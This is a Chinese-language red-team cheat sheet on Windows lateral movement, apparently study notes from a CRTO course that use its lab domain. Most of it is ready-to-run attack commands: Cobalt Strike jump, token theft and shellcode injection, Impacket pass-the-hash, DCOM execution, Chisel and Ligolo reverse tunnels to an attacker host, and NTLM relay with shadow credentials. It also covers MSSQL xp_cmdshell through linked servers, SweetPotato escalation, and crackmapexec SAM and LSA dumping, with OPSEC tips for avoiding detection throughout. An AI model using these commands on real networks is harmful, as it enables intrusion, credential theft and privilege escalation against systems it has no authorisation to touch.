# 08 - 横向移动 (Lateral Movement)

> 来源: CRTO I Ch13 (Lateral Movement), Ch14 (Session Passing), Ch17 (Pivoting), Ch20 (MS SQL Servers), 进攻辅助表/AD.md

---

## 横向移动概述

### Cobalt Strike 三种策略

| 策略 | 命令 | 说明 |
|------|------|------|
| **jump** | `jump [method] [target] [listener]` | 一键生成 Beacon 并连接 |
| **remote-exec** | `remote-exec [method] [target] [command]` | 远程执行命令，手动管理 Payload |
| **自定义** | cd + upload + run 等 | 完全自定义，最大控制 |

### 横向移动方法

| 方法 | 进程 | 权限 | 检测点 |
|------|------|------|--------|
| **WinRM** | wsmprovhost.exe | 调用用户 (高完整性) | WinRM 合法使用，误报多 |
| **PsExec** | 自定义服务 | SYSTEM | Event 4697 服务创建 |
| **WMI** | WmiPrvSE.exe | 调用用户 | WmiPrvSE 子进程 |
| **DCOM** | mmc.exe 等 | 取决于方法 | 每种方法不同，更难检测 |

---

## Windows Remote Management (WinRM)

```
beacon> jump winrm64 web.dev.cyberbotic.io smb
```

- Beacon 运行在 wsmprovhost.exe 中
- 返回以交互用户身份运行的高完整性 Beacon
- SMB Beacon 是 WinRM 横向移动的绝佳选择
- 进程是 "WinRM 插件的主机进程"，合法使用也会出现

**通过 WinRM 手动连接**:
```
evil-winrm -i <target_ip> -u <user> -p <pass>
evil-winrm -i <target_ip> -u <user> -H <hash>
evil-winrm -i <target_ip> -c cert.pem -k key.pem -S  # 证书认证
```

---

## PsExec

```
beacon> jump psexec64 fs.dev.cyberbotic.io smb
```

- 将服务二进制上传到目标 ADMIN$ 共享
- 创建并启动 Windows 服务执行二进制
- Beacon 以 SYSTEM 身份运行
- **检测**: Event 4697 服务创建
  - ServiceFileName: `\\<target>\ADMIN$\<random7chars>.exe`
  - ServiceName: `<random7chars>`
- PsExec_psh: 使用 PowerShell 单行，不复制二进制

**通过 Impacket PsExec**:
```
# 密码
impacket-psexec <user>:<pass>@<target_ip>

# Hash
impacket-psexec -hashes :<hash> <user>@<target_ip>

# Kerberos
export KRB5CCNAME=user.ccache
impacket-psexec -k -no-pass <domain>/<user>@<target>
```

---

## Windows Management Instrumentation (WMI)

```
beacon> remote-exec wmi web.dev.cyberbotic.io C:\Windows\beacon.exe
```

- 使用 WMI "process call create" 远程执行
- 进程是 WmiPrvSE.exe 的子进程
- 需要先将 payload 上传到目标
- **CoInitializeSecurity 问题**: 每个进程只能调用一次，可能影响后续 BOF 的模拟身份

**通过 Impacket WMI**:
```
impacket-wmiexec <user>:<pass>@<target_ip>
impacket-wmiexec -hashes :<hash> <user>@<target_ip>
```

---

## DCOM

```
# 使用 Invoke-DCOM (需要导入脚本)
# MMC20.Application 示例
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","<target>"))
$com.Document.ActiveView.ExecuteShellCommand("cmd.exe",$null,"/c calc.exe","7")
```

- Beacon 没有内置 DCOM 支持
- MMC20.Application: 进程是 mmc.exe 的子进程
- 其他 DCOM 对象可能有不同行为
- 每种方法以不同方式工作，更难以通用检测

---

## 会话传递 (Session Passing)

### spawn 命令

```
# 从 DNS Beacon 生成 HTTP Beacon
beacon> spawn x64 http
```

- 生成新进程并注入指定监听器的 shellcode
- 可用于在不同监听器类型间传递会话

### Foreign Listener (外部监听器)

- 从 Beacon 暂存 Meterpreter 或其他 MSF 兼容植入
- 创建: Cobalt Strike > Listeners > Add > Foreign HTTP/HTTPS
- 仅支持 x86 分阶段 payload

### shinject / shspawn

```
# shspawn 生成进程并注入
beacon> shspawn x64 C:\Payloads\msf_http_x64.bin

# shinject 注入现有进程
beacon> shinject <PID> x64 C:\Payloads\msf_http_x64.bin
```

- 注入任意 shellcode blob
- shspawn 生成新进程再注入
- shinject 注入到现有进程

---

## 令牌操作

### 令牌窃取

```
beacon> steal_token <PID>
beacon> rev2self              # 恢复原始令牌
```

- 从现有进程中窃取令牌
- 可用于提升权限或模拟其他用户

### make_token

```
beacon> make_token DEV\nlamb F3rrari
```

- 使用明文凭据创建网络登录令牌
- `netonly` 模式: 仅用于网络身份验证
- 配合 `@` 修饰符使用远程命令: `mimikatz @lsadump::dcsync`

---

## Pivoting (代理与隧道)

### SOCKS 代理

```
# 在 Beacon 上启动 SOCKS 代理
beacon> socks 1080          # SOCKS4a
beacon> socks 1080 socks5   # SOCKS5
```

- 代理绑定在 Team Server 的所有接口上
- 流量速度受 Beacon 休眠时间影响
- `sleep 0` 获得最佳交互体验，但降低隐蔽性
- SOCKS5 提供身份验证和额外日志

### ProxyChains (Linux 工具)

```
# 配置 proxychains.conf
socks4 127.0.0.1 1080
# 或
socks5 127.0.0.1 1080

# 使用
proxychains nmap -Pn -sT -p 445,3389,5985 10.10.122.10
proxychains impacket-wmiexec DEV/jking@10.10.122.30
```

- ICMP 和 SYN 扫描无法隧道传输
- 必须使用 `-Pn` (禁用 ping 发现) 和 `-sT` (TCP 连接扫描)

### Proxifier (Windows 工具)

- 通过 GUI 配置 SOCKS 代理规则
- 可按应用程序和目标主机过滤
- 配合 `runas /netonly` 使用 Kerberos 身份验证
- 代理 DNS 到 SOCKS5 解决内网 DNS 解析

### 反向端口转发

```
beacon> rportfwd 8080 10.10.5.50 80
```

- 将目标端口流量通过 C2 通道隧道传输到 Team Server
- 绕过防火墙/网络隔离限制
- **OPSEC**: 监听端口会触发 Windows 防火墙警报
- 必须先用 `netsh advfirewall` 创建允许规则

### Chisel 隧道

```
# 服务端 (攻击机)
./chisel server --port 9000 --reverse

# 客户端 (目标)
.\chisel.exe client <source_ip>:9000 R:socks
```

### Ligolo 隧道

```
# 代理端 (攻击机)
sudo ligolo-proxy -selfcert

# Agent 端 (目标)
Start-Process ligolo-agent.exe -ArgumentList "-connect <source_ip>:11601 -ignore-cert"

# 会话管理 (ligolo 会话中)
session                    # 选择代理
ifconfig                   # 查看接口
interface_create --name "evil-cha"    # 创建 TUN 接口
interface_add_route --name evil-cha --route 192.168.2.0/24  # 添加路由
tunnel_start --tun evil-cha           # 启动隧道

# 端口转发
listener_add --addr 0.0.0.0:1234 --to 127.0.0.1:4321 --tcp
```

### SSH 隧道

```
# 远程端口转发
ssh -N -R 127.0.0.1:2080:10.4.50.215:5432 clay64@<source_ip> -i id_rsa

# 本地端口转发
ssh -N -L 127.0.0.1:2080:10.4.50.215:5432 clay64@<target_ip> -i id_rsa

# Windows netsh 端口转发
netsh interface portproxy add v4tov4 listenport=2222 listenaddress=<target_ip> connectport=22 connectaddress=<source_ip>
```

---

## Kerberos 代理 (Pivoting with Kerberos)

```
# 使用 AES 密钥通过代理获取 TGT
proxychains getTGT.py -dc-ip 10.10.122.10 -aesKey <key> dev.cyberbotic.io/jking

# 设置环境变量
export KRB5CCNAME=jking.ccache

# 使用票据代理执行
proxychains psexec.py -dc-ip 10.10.122.10 -target-ip 10.10.122.30 dev.cyberbotic.io/jking@web.dev.cyberbotic.io

# kirbi 转 ccache
python3 ticketConverter.py bfarmer.kirbi bfarmer.ccache
```

- 在 Windows 上通过 Rubeus tgtdeleg 获取 TGT
- 通过 Proxifier + runas /netonly + Rubeus ptt/s4u 使用

---

## NTLM 中继

### 前提条件

- 需要 PortBender 驱动重定向 SMB 流量
- Windows Server 2022 DC 默认启用 SMB 签名，使此攻击不可行
- 组合: WinDivert 重定向 + rportfwd + ntlmrelayx + SOCKS

### 实施流程

```
1. WinDivert 将 445 → 8445
2. rportfwd 8445 将流量转发到 Team Server:445
3. ntlmrelayx 在 Team Server 上监听并中继
4. SOCKS 代理将响应发回
```

### 强制认证技术

| 技术 | 工具 |
|------|------|
| 打印机 Spooler | SpoolSample |
| MS-EFS | PetitPotam |
| 通用触发 | SharpSystemTriggers |
| 1x1 邮件图片 | 嵌入 UNC 路径 |
| Windows 快捷方式 | 图标指向 UNC 路径 |
| WebDAV | 通过 HTTP 触发 |

### WebDAV 中继

```
# 检查 WebClient 服务
beacon> inline-execute C:\Tools\WebClient\WebClientBOF\WebClient.o

# ntlmrelayx 中继到 LDAP
sudo proxychains ntlmrelayx.py -t ldaps://dc-2.dev.cyberbotic.io --delegate-access --no-smb2support --http-port 8888

# 影子凭据
sudo proxychains ntlmrelayx.py -t ldaps://dc-2.dev.cyberbotic.io --shadow-credentials --no-smb2support --http-port 8888
```

---

## MS SQL Server 攻击

### 枚举与连接

```
# 通过 SPN 枚举 SQL Server
beacon> powershell Get-SQLInstanceDomain

# 测试连接
beacon> powershell Get-SQLConnectionTest -Instance "sql-2.dev.cyberbotic.io,1433"

# SQLRecon 枚举
beacon> execute-assembly C:\Tools\SQLRecon\SQLRecon\bin\Release\SQLRecon.exe /a:wintoken /h:sql-2.dev.cyberbotic.io,1433 /m:whoami
```

### 模拟 (Impersonation)

```sql
-- 查找可模拟的账户
SELECT * FROM sys.server_permissions WHERE permission_name = 'IMPERSONATE';

-- 关联 principal_id 到名称
SELECT name, principal_id, type_desc, is_disabled FROM sys.server_principals;
```

- SQLRecon: `/m:iwhoami` 和 `/m:iquery` (带 `@` 前缀模拟)
- 任何 Domain Users 被授予模拟服务账户 = 安全问题

### 命令执行 (xp_cmdshell)

```sql
-- 检查状态 (0=禁用, 1=启用)
SELECT value FROM sys.configurations WHERE name = 'xp_cmdshell';

-- 启用 xp_cmdshell
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

-- 执行命令
EXEC xp_cmdshell 'whoami';
```

**OPSEC**: 操作后恢复原始配置

### 链接服务器 (Linked Servers)

```sql
-- 发现链接
SELECT srvname, srvproduct, rpcout FROM master..sysservers;

-- 通过 OpenQuery 查询链接服务器
SELECT * FROM OPENQUERY("SQL-1.CYBERBOTIC.IO", 'select @@servername');

-- 启用 RPC Out 并启用 xp_cmdshell
EXEC('sp_configure ''show advanced options'', 1; reconfigure;') AT [sql-1.cyberbotic.io];
EXEC('sp_configure ''xp_cmdshell'', 1; reconfigure;') AT [sql-1.cyberbotic.io];

-- 通过 OpenQuery 执行命令 (需要前置虚拟查询)
SELECT * FROM OPENQUERY("sql-1.cyberbotic.io", 'select @@servername; exec xp_cmdshell ''powershell -enc <base64>''');
```

### 权限提升 — SeImpersonatePrivilege

- NT Service\MSSQLSERVER 拥有 SeImpersonatePrivilege
- SweetPotato 工具集利用此权限:
  - PrintSpoofer
  - JuicyPotato
  - EfsRpc
- 强制 SYSTEM 服务认证到恶意命名管道 → 模拟 SYSTEM

```
beacon> execute-assembly C:\Tools\SweetPotato\SweetPotato\bin\Release\SweetPotato.exe -p C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -a "-w hidden -enc <base64>"
```

---

## 横向移动工具速查

### 凭据使用

```
# 密码
evil-winrm -i <target> -u <user> -p <pass>
impacket-wmiexec <user>:<pass>@<target>
impacket-psexec <user>:<pass>@<target>
xfreerdp /u:<user> /d:<domain> /v:<target> /p:<pass> /cert-ignore

# NTLM Hash
evil-winrm -i <target> -u <user> -H <hash>
impacket-wmiexec -hashes :<hash> <user>@<target>
impacket-psexec -hashes :<hash> <user>@<target>
xfreerdp /u:<user> /d:<domain> /v:<target> /pth:<hash> /cert-ignore

# PFX 证书
openssl pkcs12 -in auth.pfx -nokeys -out cert.pem
openssl pkcs12 -in auth.pfx -nocerts -out key.pem -nodes
evil-winrm -i <target> -c cert.pem -k key.pem -S

# SMB
smbclient //<target>/<share> -U <user>
smbclient //<target>/<share> -U <user> --pw-nt-hash <hash>
```

### 批量横向

```
# netexec
netexec smb 10.10.12.13-14 -u <user> -p <pass> -x "whoami /priv"
netexec winrm 10.10.12.13-14 -u <user> -p <pass>

# crackmapexec
crackmapexec smb 10.10.12.13-14 -u <user> -p <pass> -x "whoami"
crackmapexec smb 10.10.12.13-14 -u <user> -p <pass> --sam
crackmapexec smb 10.10.12.13-14 -u <user> -p <pass> --lsa
```

### 支持的协议

netexec: smb, winrm, wmi, rdp, vnc, ssh, ftp, ldap, mssql
crackmapexec: smb, winrm, ftp, ssh, mssql, rdp, ldap

---

## OPSEC 注意事项

1. **PsExec**: 服务创建 (4697) 事件在大多数环境中相对罕见
2. **WinRM**: 合法管理用途广泛，误报多
3. **WMI**: WmiPrvSE 子进程创建可被追踪
4. **DCOM**: 每种方法行为不同，较难通用检测
5. **SOCKS 代理**: 流量速度受 Beacon 休眠时间影响
6. **反向端口转发**: 监听端口触发 Windows 防火墙警报
7. **NTLM 中继**: WinDivert 驱动加载是主要检测点
8. **MS SQL**: xp_cmdshell 使用后务必恢复原始配置
9. **令牌操作**: make_token 仅在当前进程有效
10. **RDP**: 登录可能将在线用户挤下线
